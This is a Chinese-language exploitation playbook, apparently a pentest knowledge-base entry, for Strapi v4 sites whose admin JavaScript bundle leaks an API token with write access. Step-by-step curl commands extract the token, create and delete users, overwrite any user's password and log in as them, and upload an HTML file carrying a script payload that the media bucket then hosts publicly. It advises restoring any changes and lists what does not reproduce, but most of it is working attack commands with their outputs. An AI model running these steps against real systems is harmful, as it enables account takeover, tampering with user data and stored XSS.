# Strapi 管理端 bundle 内联 Token 的写侧利用：users-permissions 任意增删改 + 任意内容上传公开托管

## 一句话结论
`/admin/main.<hash>.js` 里公开可读的构建期 token，若被后端授予 REST 内容 API 的写权限，
则 `Authorization: Bearer <token>` 就是一套**完整的用户管理后台**：
`POST /api/users` 建号、`PUT /api/users/{id}` 改任意字段（含 `password` → 直接账号接管）、
`DELETE /api/users/{id}` 删号；同时 `POST /api/upload` 无 MIME/扩展名白名单，
上传的 `.html/.svg/.js/.php` 会按声明的 `Content-Type` 在官方媒体对象存储上**公开托管**。

读侧（`GET /api/users?populate=*` 全量用户表）见知识库条目
`strapi-admin-bundle-token-as-bearer-content-api-users-unauth`（id 884），本文只讲**写侧**与**上传面**。

---

## 前置条件
1. 目标 Strapi v4 部署，`/admin/` 存在；`/admin/main.<hash>.js` 匿名可读，且用 webpack DefinePlugin
   把 `STRAPI_ADMIN_STRAPI_AUTH_TOKEN` 字面量打进 bundle（bundle 里形如 `STRAPI_ADMIN_STRAPI_AUTH_TOKEN:"<256 hex>"`）。
2. 该 token 在 `plugin::users-permissions` 上被授予 **create / update / delete**（以及 `upload` 的写入）权限。
   默认 Strapi 不这么配 —— 命中说明目标把自定义 token 当"服务端内部调用凭证"，并在角色权限里放开了写。
3. 只接受 `Authorization: Bearer <完整 256 hex>` 一种形式；`Token` 前缀、裸值、`x-api-key`、
   `Cookie: auth._token.local=` 全部无效。
4. 本机有 TUN/fake-IP/全局代理时 curl 加 `--noproxy '*'`（Windows 用 `curl.exe`），否则可能拿到代理拦截页误判。
5. 写操作会真实改生产数据：**只用自己的探针账号**；确需验证真实记录被篡改，先 GET 备份原值、
   改完立刻 PUT 还原并 GET 复核。

---

## 第 0 步 · 现取 token（bundle hash 每次构建都变）
```bash
HOST=admin.example.com

curl -sk --noproxy '*' "https://$HOST/admin/" -o idx.html
grep -oE '/admin/[A-Za-z0-9._~-]+\.js' idx.html | sort -u
# 期望 /admin/runtime~main.<hash>.js 与 /admin/main.<hash>.js

curl -sk --noproxy '*' --compressed -D h.txt -o m.js \
  "https://$HOST/admin/main.<hash>.js"
grep -i '^content-type' h.txt       # 必须 text/javascript；200+text/html 是 SPA fallback，无效
ls -l m.js                          # 数百 KB~数 MB 才是真 bundle

grep -oE 'STRAPI_ADMIN_STRAPI_AUTH_TOKEN:"[^"]*"' m.js
# → STRAPI_ADMIN_STRAPI_AUTH_TOKEN:"<REDACTED 256 HEX>"
```

---

## 第 1 步 · 真假分叉基线（先确认通道，再动手写）

Strapi 在**权限不足/无凭证**时抛 `InternalServerError`，不是 401：
```bash
TOKEN='<REDACTED 256 HEX>'

# 阴性基线
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  "https://$HOST/api/users/count"
# → 500 / 99B  {"data":null,"error":{"status":500,"name":"InternalServerError"}}

# 阳性
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/api/users/count"
# → 200 / "1762"
```
判据：**同一 URL 有无 Bearer 的稳定分叉（200 + 数字 vs 500/99B）**。
若两种都 200 → 是"角色权限全放开"，不是本 token 泄露的利用，另立条目；
若两种都 500 → token 无效/已轮换/该实例未开内容 API。

---

## 第 2 步 · 创建用户（写入权限的第一发判据）

`role` 必填，缺了会 500（这是最常踩的坑，别误判为无权限）：
```bash
curl -sk --noproxy '*' -X POST "https://$HOST/api/users" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -w '\n%{http_code} %{size_download}\n' \
  -d '{"email":"probe<rand>@example.com","username":"probe<rand>","password":"Pr0be<rand>!Aa","role":1,"confirmed":true,"blocked":false}'
# → 201 / 1059B  {"id":1785,"email":"probe<rand>@example.com","confirmed":true,"blocked":false,...}
```
* `role:1` 是 `users-permissions` 的 Authenticated 角色 id（默认部署通常 1=Authenticated、2=Public）。
  不确定时先 `GET /api/users-permissions/roles`（同一 token）确认，别硬编码到别的站点。
* 同一 body 去掉 `Authorization` → 500/99B，这就是"写权限确实由该 token 解锁"的阴性对照。

---

## 第 3 步 · 任意字段改写 → 口令写入即账号接管

对任意 `id` 逐个字段 PUT，**每次写后立刻 GET 回读**（不要相信 PUT 的状态码）：

```bash
PUT /api/users/<ID>   Authorization: Bearer $TOKEN   Content-Type: application/json
{"email":"probe<rand>new@example.com"}
{"phoneNumber":"9999000000"}                       # 自由格式字符串，可带国家码
{"password":"Zz<rand>!Aa"}
{"verificationCode":"9999","verificationCodeType":"login"}
{"membershipTier":"PLATINUM"}
{"blocked":true}
{"role":1}
```
实测全部 → `200`，`GET /api/users/<ID>` 回读为新值（email/phoneNumber/verificationCode/
membershipTier/blocked/role 逐项生效）。

**关键：口令是否真可用，必须用登录接口证明**（否则只是字段落库）：
```bash
curl -sk --noproxy '*' -X POST "https://$HOST/api/auth/local" \
  -H 'Content-Type: application/json' \
  -d '{"identifier":"probe<rand>new@example.com","password":"Zz<rand>!Aa"}' \
  -w '\n%{http_code}\n'
# → 200 / 1039B  {"jwt":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","user":{"id":1784,"email":"..."}}
```
拿到 jwt = **PUT password 即账号接管原语**（对任意真实用户同样成立）。

真实用户验证（务必还原）：
```bash
GET  /api/users/248                      # 先记录原 email / phoneNumber
PUT  /api/users/248 {"email":"probe<rand>@example.com"}   # → 200
GET  /api/users/248                      # 回读确认被改
PUT  /api/users/248 {"email":"<原值>"}   # 立刻还原
GET  /api/users/248                      # 复核还原成功
```

---

## 第 4 步 · 删除用户
```bash
curl -sk --noproxy '*' -X DELETE -H "Authorization: Bearer $TOKEN" \
  -w '\n%{http_code}\n' "https://$HOST/api/users/1785"
# → 200（回显被删记录）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" "https://$HOST/api/users/1785"
# → 204 / 0B
```
只删自己建的探针号，**不要碰生产账号**。

---

## 第 5 步 · 任意文件上传 + 公开托管（存储型脚本面）

```bash
printf '<html><body><script>alert(document.domain)</script>PROBE</body></html>' > p.html

curl -sk --noproxy '*' -X POST "https://$HOST/api/upload" \
  -H "Authorization: Bearer $TOKEN" \
  -F 'files=@p.html;type=text/html' \
  -w '\n%{http_code}\n'
# → 200 / [{"id":1030,"mime":"text/html",
#            "url":"https://<media-bucket>.s3.<region>.amazonaws.com/p_<hash>.html"}]
```
回读（**不要带任何凭据**，证明是公开托管）：
```bash
curl -sk --noproxy '*' -D - "<返回的 url>"
# → 200，Content-Type: text/html，正文原样回显 <script>...</script>
```
实测同族：`.svg` / `.js` / `.php` 同样被收；甚至"文件名 `.png` + 声明 `text/html`"也照收。
→ 任意内容托管 + 媒体域（通常与被测主站不同源）脚本执行面；若媒体域与业务域同源或同父域可读 Cookie，
可升级为存储型 XSS。上传去 Authorization 同一文件 → 500/99B（阴性基线）。

---

## 边界与证否（写报告时别越界）
| 项目 | 实测结果 | 含义 |
|---|---|---|
| `/content-manager/collection-types/<uid>` GET/POST/PUT 带同 token | 401 / 119B | token 作用域是 REST 内容 API，不是 admin 后台；这也是"非任意 Bearer 放行"的负控 |
| `/api/users?fields=password` | 不回口令哈希 | 只能写不能读哈希，接管靠"改口令 + 登录"而非"读哈希离线爆破" |
| `/api/events` POST | 405 | 不是所有 content-type 都开写 |
| `/admin/users/me` | 401 | admin JWT 通道独立，别据此否定 token |
| 写操作是否传播到同域其它后端（如主站 webapi 的 MySQL） | check-email 仍只认旧邮箱；对写入的新手机号 otp/login → 422 ACCOUNT_NOT_CREATED | Strapi 写只落 Strapi 库，跨系统联动通常为阴性，别在报告里外推 |
| 上传后能否 RCE | 仅静态回放，未见服务端执行 | 定位为"任意内容托管/存储型 XSS 面"，不要写 "RCE" |

**证伪条件**：若带 Bearer 的 POST/PUT/DELETE 返回 500/401 且 GET 回读无变化，或带/不带 token 状态码一致
→ 本条不成立（目标未开放写权限，或 token 已轮换）。

---

## 常见失败原因
1. **零头基线当"接口坏了"**：500/99B 是本类的阴性基线，必须拿它做对照。
2. **POST /api/users 少 `role` 字段 → 500**，误判成"无写权限"。补 `"role":1` 即 201。
3. **只试 `Token` / 裸值 / `x-api-key` / Cookie** → 全 500，只有 `Bearer` 有效。
4. **PUT 返回 200 就下结论** → 必须 GET 回读；部分字段可能被 sanitize 掉。
5. **改口令后不登录验证** → 无法证明"账号接管"，只是字段写入。
6. **用旧 bundle hash** → 每次从 `/admin/` 重新提取。
7. **把 `/content-manager/*` 401 当 token 无效** → 那是正常负控。
8. **上传后拿到 URL 就报 RCE** → 必须匿名回读校验 `Content-Type` 与正文；只有静态回放就按内容托管定级。
9. **生产写操作不复原** → 改真实用户记录后必须 PUT 还原 + GET 复核；只删自己的探针号。

---

## 相关条目
- `strapi-admin-bundle-token-as-bearer-content-api-users-unauth`（id 884）：同一泄露点的**读侧**（全量用户表 / OTP / FCM token 导出），本文是其写侧延续。
- `strapi-admin-bundle-defineplugin-env-token-leak`（id 852）：token 泄露点与取法（bundle 定位、Content-Type 校验）。
- `strapi-s3-media-bucket-anon-listbucket-public-read-pii`（id 840）：媒体桶匿名 ListBucket/公开读，可与本文上传面组合。
- `strapi-public-contenttype-populate-createdby-admin-password`（id 841）：无需 token 的公开 content-type 泄露路径，可作平行验证。